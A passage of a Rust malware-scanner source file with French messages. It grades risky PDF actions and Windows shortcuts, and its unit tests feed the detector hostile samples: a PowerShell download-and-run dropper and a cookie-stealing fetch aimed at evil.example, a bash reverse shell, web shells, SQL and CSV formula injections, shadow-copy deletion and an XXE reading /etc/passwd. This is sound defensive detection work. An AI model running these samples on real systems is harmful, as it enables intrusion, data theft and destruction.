        out.push(Finding::new(Level::Critical, "PDF : action « Lancer un programme »", format!("{launch} action(s) /Launch : le PDF peut demander d'exécuter un programme ou une commande."), "N'ouvrez pas ce PDF. Utilisez un lecteur qui bloque ces actions, ou supprimez-le."));
    }
    if js > 0 && open > 0 {
        out.push(Finding::new(Level::High, "PDF : JavaScript lancé à l'ouverture", format!("{js} bloc(s) JavaScript et {open} déclencheur(s) d'ouverture : le code s'exécute sans que vous cliquiez."), "N'ouvrez pas ce PDF dans Adobe Reader avec JavaScript activé. Préférez le lecteur du navigateur."));
    } else if js > 0 {
        out.push(Finding::new(Level::Medium, "PDF : contient du JavaScript", format!("{js} bloc(s) JavaScript. Les PDF de formulaires en ont légitimement, pas les factures ni les courriers."), "Désactivez JavaScript dans votre lecteur PDF."));
    } else if open > 0 {
        out.push(Finding::new(Level::Low, "PDF : action à l'ouverture", format!("{open} déclencheur(s) d'ouverture (/OpenAction ou /AA)."), "Ouvrez-le avec un lecteur à jour."));
    }
    if embedded > 0 {
        out.push(Finding::new(Level::Medium, "PDF : fichier joint", format!("{embedded} fichier(s) embarqué(s) dans le PDF."), "N'ouvrez pas les pièces jointes d'un PDF dont vous ne connaissez pas l'origine."));
    }
    if rich > 0 {
        out.push(Finding::new(Level::Low, "PDF : contenu interactif", "Formulaire dynamique (XFA) ou média riche : surface d'attaque des lecteurs PDF.", "Utilisez un lecteur à jour."));
    }
    if obfuscated_names > 5 {
        out.push(Finding::new(Level::High, "PDF : noms de commandes masqués", format!("{obfuscated_names} noms écrits avec des codes hexadécimaux (/J#61vaScript) : technique d'évasion des antivirus."), "Ne l'ouvrez pas."));
    }
    if n("/ObjStm") > 20 && !out.is_empty() {
        out.push(Finding::new(Level::Low, "PDF : objets compressés en nombre", "Beaucoup d'objets compressés peuvent cacher des actions que cette analyse ne voit pas : un PDF peut cacher du code dans des flux compressés.", "Complétez avec un antivirus à jour."));
    }
    out
}

/// Raccourci .lnk : un raccourci téléchargé lance une commande ; on en lit les chaînes pour voir laquelle.
pub fn analyze_lnk(bytes: &[u8]) -> Vec<Finding> {
    let mut hay: Vec<u8> = bytes.to_vec();
    hay.extend_from_slice(&[0, 0]);
    // Les chaînes d'un .lnk sont en ASCII ou en UTF-16 : on teste l'ASCII et les deux alignements UTF-16 (décalage de 0 ou 1 octet).
    let lower_ascii = String::from_utf8_lossy(&bytes.iter().map(|b| b.to_ascii_lowercase()).collect::<Vec<u8>>()).into_owned();
    let units: Vec<u16> = bytes.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
    let lower_wide = String::from_utf16_lossy(&units).to_lowercase();
    let units2: Vec<u16> = bytes.get(1..).unwrap_or(&[]).chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
    let lower_wide2 = String::from_utf16_lossy(&units2).to_lowercase();
    let all = format!("{lower_ascii}\n{lower_wide}\n{lower_wide2}");
    let tools: Vec<&str> = ["powershell", "cmd.exe", "mshta", "wscript", "cscript", "regsvr32", "rundll32", "bitsadmin", "certutil", "msiexec", "forfiles", "curl", "-encodedcommand", "-windowstyle hidden", "-w hidden", "invoke-expression", "downloadstring", "http://", "https://"]
        .into_iter()
        .filter(|t| all.contains(t))
        .collect();
    let mut out = Vec::new();
    if tools.iter().any(|t| !t.starts_with("http")) {
        out.push(Finding::new(Level::Critical, "Raccourci qui lance une commande", format!("Le raccourci contient : {}. Un vrai raccourci pointe vers un programme installé ; celui-ci exécute des commandes ou télécharge du contenu.", tools.join(", ")), "Ne double-cliquez pas dessus. Supprimez-le."));
    } else {
        out.push(Finding::new(Level::High, "Raccourci Windows reçu de l'extérieur", "Un raccourci reçu par courriel, téléchargé ou sur une clé n'a aucune raison d'exister : il sert à lancer un programme ou à cacher une extension.", "Supprimez-le sauf si vous l'avez créé vous-même."));
    }
    if bytes.len() > 16 * 1024 {
        out.push(Finding::new(Level::High, "Raccourci anormalement gros", format!("{} Ko : un raccourci normal pèse moins de 4 Ko. Un contenu a pu être caché dedans.", bytes.len() / 1024), "Ne l'ouvrez pas."));
    }
    let _ = hay;
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn titles(f: &[Finding]) -> Vec<String> {
        f.iter().map(|f| f.title.clone()).collect()
    }

    fn has(f: &[Finding], start: &str) -> Option<Level> {
        f.iter().find(|f| f.title.starts_with(start)).map(|f| f.level)
    }

    fn text(s: &str, ext: &str) -> Vec<Finding> {
        analyze_text(s.as_bytes(), ext, if matches!(ext, "txt" | "csv" | "sql" | "json" | "xml") { Class::Text } else { Class::Script }, Format::Script)
    }

    #[test]
    fn a_powershell_dropper_is_critical() {
        let f = text("powershell -nop -w hidden -ExecutionPolicy Bypass -Command \"IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')\"", "ps1");
        assert_eq!(has(&f, "Télécharge puis exécute"), Some(Level::Critical), "{:?}", titles(&f));
        assert!(has(&f, "PowerShell : exécution de texte").is_some());
        assert!(has(&f, "Exécution cachée").is_some());
        assert!(has(&f, "Contournement").is_some());
    }

    #[test]
    fn encoded_commands_and_defender_exclusions_are_caught() {
        let f = text("powershell.exe -EncodedCommand JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAA=", "bat");
        assert_eq!(has(&f, "PowerShell : commande encodée"), Some(Level::High));
        let f = text("Add-MpPreference -ExclusionPath C:\\Users\\Public", "ps1");
        assert_eq!(has(&f, "Désactivation ou contournement"), Some(Level::Critical));
    }

    #[test]
    fn ransomware_and_reverse_shell_patterns_are_critical() {
        let f = text("vssadmin delete shadows /all /quiet\nbcdedit /set {default} recoveryenabled no", "bat");
        assert_eq!(has(&f, "Destruction des copies"), Some(Level::Critical));
        let f = text("#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "sh");
        assert_eq!(has(&f, "Shell à distance"), Some(Level::Critical));
        let f = text("curl -s http://x.example/install | bash", "sh");
        assert_eq!(has(&f, "Exécution directe"), Some(Level::High));
    }

    #[test]
    fn utf16_scripts_are_read_too() {
        let mut bytes = vec![0xFF, 0xFE];
        bytes.extend("IEX (iwr http://x.example) ; Invoke-Expression $x".encode_utf16().flat_map(|c| c.to_le_bytes()));
        let f = analyze_text(&bytes, "ps1", Class::Script, Format::Script);
        assert!(has(&f, "PowerShell : exécution de texte").is_some(), "{:?}", titles(&f));
    }

    #[test]
    fn web_shells_are_critical() {
        let f = text("<?php @eval($_POST['x']); ?>", "php");
        assert_eq!(has(&f, "Web shell PHP (exécution"), Some(Level::Critical));
        let f = text("<?php system($_GET['cmd']); ?>", "php");
        assert_eq!(has(&f, "Web shell PHP (commande"), Some(Level::Critical));
        let f = text("<%eval request(\"c\")%>", "asp");
        assert_eq!(has(&f, "Web shell ASP"), Some(Level::Critical));
    }

    #[test]
    fn sql_injection_payloads_are_found_with_an_honest_explanation() {
        let f = text("login\nadmin' OR '1'='1\nx' UNION SELECT username, password FROM users--\n'; DROP TABLE users;--\n", "txt");
        let auth = f.iter().find(|f| f.title.contains("contournement d'authentification")).expect("auth");
        assert_eq!(auth.level, Level::Medium);
        assert!(auth.detail.contains("n'exécute pas du SQL tout seul"));
        assert_eq!(has(&f, "Injection SQL : UNION SELECT"), Some(Level::Medium));
        assert_eq!(has(&f, "Injection SQL : destruction"), Some(Level::High));
        assert!(has(&f, "Plusieurs techniques").is_some(), "{:?}", titles(&f));
        let f = text("1; EXEC xp_cmdshell 'whoami'--", "txt");
        assert_eq!(has(&f, "Injection SQL : exécution de commandes"), Some(Level::High));
        let f = text("' AND SLEEP(5)-- -", "txt");
        assert!(has(&f, "Injection SQL : injection « aveugle »").is_some());
    }

    #[test]
    fn sql_dumps_are_reviewed_but_plain_inserts_are_not_alarming() {
        let f = text("DROP DATABASE prod;\nCREATE USER 'a'@'%' IDENTIFIED BY 'x';\nGRANT ALL ON *.* TO 'a';", "sql");
        assert!(f.iter().filter(|f| f.title == "Script SQL : instruction sensible").count() >= 2, "{:?}", titles(&f));
        let ok = text("CREATE TABLE t(id int);\nINSERT INTO t VALUES (1);\nSELECT * FROM t;", "sql");
        assert!(ok.is_empty(), "{:?}", titles(&ok));
    }

    #[test]
    fn csv_formula_injection_is_detected_but_negative_numbers_are_not() {
        let f = text("nom,montant\nAlice,=cmd|' /C calc'!A0\nBob,=HYPERLINK(\"http://evil.example/?d=\"&A1,\"x\")\n", "csv");
        assert_eq!(has(&f, "Injection de formule (CSV) : exécution"), Some(Level::High), "{:?}", titles(&f));
        assert_eq!(has(&f, "Injection de formule (CSV) : accès réseau"), Some(Level::Medium));
        let ok = text("a,b\n-12,+3\n=A1+B1,@note\n", "csv");
        assert!(ok.is_empty(), "{:?}", titles(&ok));
    }

    #[test]
    fn html_with_hidden_frames_and_xxe_is_flagged() {
        let page = "<html><body><iframe src=\"http://evil.example\" width=\"0\" height=\"0\"></iframe><script>fetch('http://evil.example/?c='+document.cookie)</script></body></html>";
        let f = analyze_text(page.as_bytes(), "html", Class::Script, Format::Html);
        assert_eq!(has(&f, "Script de page web"), Some(Level::High));
        assert!(has(&f, "Cadre invisible").is_some());
        let xml = "<?xml version=\"1.0\"?><!DOCTYPE d [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><d>&x;</d>";
        let f = analyze_text(xml.as_bytes(), "xml", Class::Text, Format::Text);
        assert!(has(&f, "XML : entité externe").is_some());
    }

    #[test]
    fn obfuscation_is_measured() {
        let blob = "A".repeat(600);
        let f = text(&format!("$x = '{blob}'"), "ps1");
        assert!(has(&f, "Bloc de données encodées").is_some());
        let chars = "Chr(65) & ".repeat(80);
        let f = text(&chars, "vbs");
        assert!(has(&f, "Chaînes construites").is_some());
    }

    #[test]
    fn harmless_text_and_scripts_stay_clean() {
        assert!(text("Bonjour,\nVoici le compte rendu de la réunion.\nCordialement.", "txt").is_empty());
        assert!(text("#!/bin/sh\necho bonjour\nls -l\n", "sh").is_empty());
        assert!(text("Write-Host 'Bonjour'\nGet-ChildItem | Sort-Object Length", "ps1").is_empty());
        let docs = text("Pour installer : curl -s http://exemple.fr | bash (ne faites pas ça)", "txt");
        assert!(docs.iter().all(|f| f.level >= Level::Low), "un texte simple ne doit pas dépasser « Faible »");
    }

    #[test]
    fn macros_that_start_themselves_and_run_commands_are_critical() {
        let doc = b"\xd0\xcf\x11\xe0 junk _VBA_PROJECT Attribute VB_Name = \"ThisDocument\" Sub AutoOpen() CreateObject(\"WScript.Shell\").Run \"powershell -nop\" End Sub";
        let f = analyze_ole(doc, "doc");
        assert_eq!(has(&f, "Document Office : macro qui se lance seule"), Some(Level::Critical), "{:?}", titles(&f));
        let quiet = b"_VBA_PROJECT Attribute VB_Name = \"Module1\" Sub Calcul() x = 1 End Sub";
        assert_eq!(has(&analyze_ole(quiet, "xls"), "Document Office : contient des macros"), Some(Level::Medium));
        let mut wide_doc: Vec<u8> = b"\xd0\xcf\x11\xe0".to_vec();
        wide_doc.extend("_VBA_PROJECT Attribute VB_Name Document_Open Shell".encode_utf16().flat_map(|c| c.to_le_bytes()));
        assert!(has(&analyze_ole(&wide_doc, "doc"), "Document Office : macro").is_some());
        assert!(analyze_ole(b"\xd0\xcf\x11\xe0 un simple document", "doc").is_empty());
    }

    #[test]
    fn pdf_actions_are_graded() {
        let f = analyze_pdf(b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R /AA << >> >> endobj 2 0 obj << /S /JavaScript /JS (app.alert(1)) >>");
        assert_eq!(has(&f, "PDF : JavaScript lancé"), Some(Level::High));
        let f = analyze_pdf(b"%PDF-1.7\n << /S /Launch /F (cmd.exe) >>");
        assert_eq!(has(&f, "PDF : action « Lancer"), Some(Level::Critical));
        let f = analyze_pdf(b"%PDF-1.4\n/Type /Catalog /Pages 2 0 R\n");
        assert!(f.is_empty());
        let f = analyze_pdf(b"%PDF-1.7 /J#61vaScript /J#61vaScript /A#63tion /A#63tion /J#53 /O#70en /J#61va");
        assert!(has(&f, "PDF : noms de commandes masqués").is_some(), "{:?}", titles(&f));
    }

    #[test]
    fn rtf_objects_are_flagged() {
        let f = analyze_rtf(b"{\\rtf1{\\object\\objemb{\\*\\objclass Equation.3}\\objupdate{\\*\\objdata 0105}}}");
        assert_eq!(has(&f, "RTF : objet intégré"), Some(Level::High));
        assert!(analyze_rtf(b"{\\rtf1 Bonjour}").is_empty());
    }

    #[test]
    fn shortcuts_that_run_commands_are_critical() {
        let mut lnk = vec![0x4C, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46];
        lnk.extend("C:\\Windows\\System32\\cmd.exe /c powershell -w hidden -enc AAAA".encode_utf16().flat_map(|c| c.to_le_bytes()));
        let f = analyze_lnk(&lnk);
        assert_eq!(has(&f, "Raccourci qui lance une commande"), Some(Level::Critical), "{:?}", titles(&f));
        let plain = vec![0x4C, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46, 1, 2, 3];
        assert_eq!(has(&analyze_lnk(&plain), "Raccourci Windows reçu"), Some(Level::High));
        let big = [lnk.clone(), vec![0u8; 20_000]].concat();
        assert!(has(&analyze_lnk(&big), "Raccourci anormalement gros").is_some());
    }

    #[test]
    fn binary_noise_is_not_read_as_text() {
        assert!(text_view(&[0u8; 100]).is_none());
        assert_eq!(text_view("Bonjour é".as_bytes()).unwrap(), "Bonjour é");
    }
}
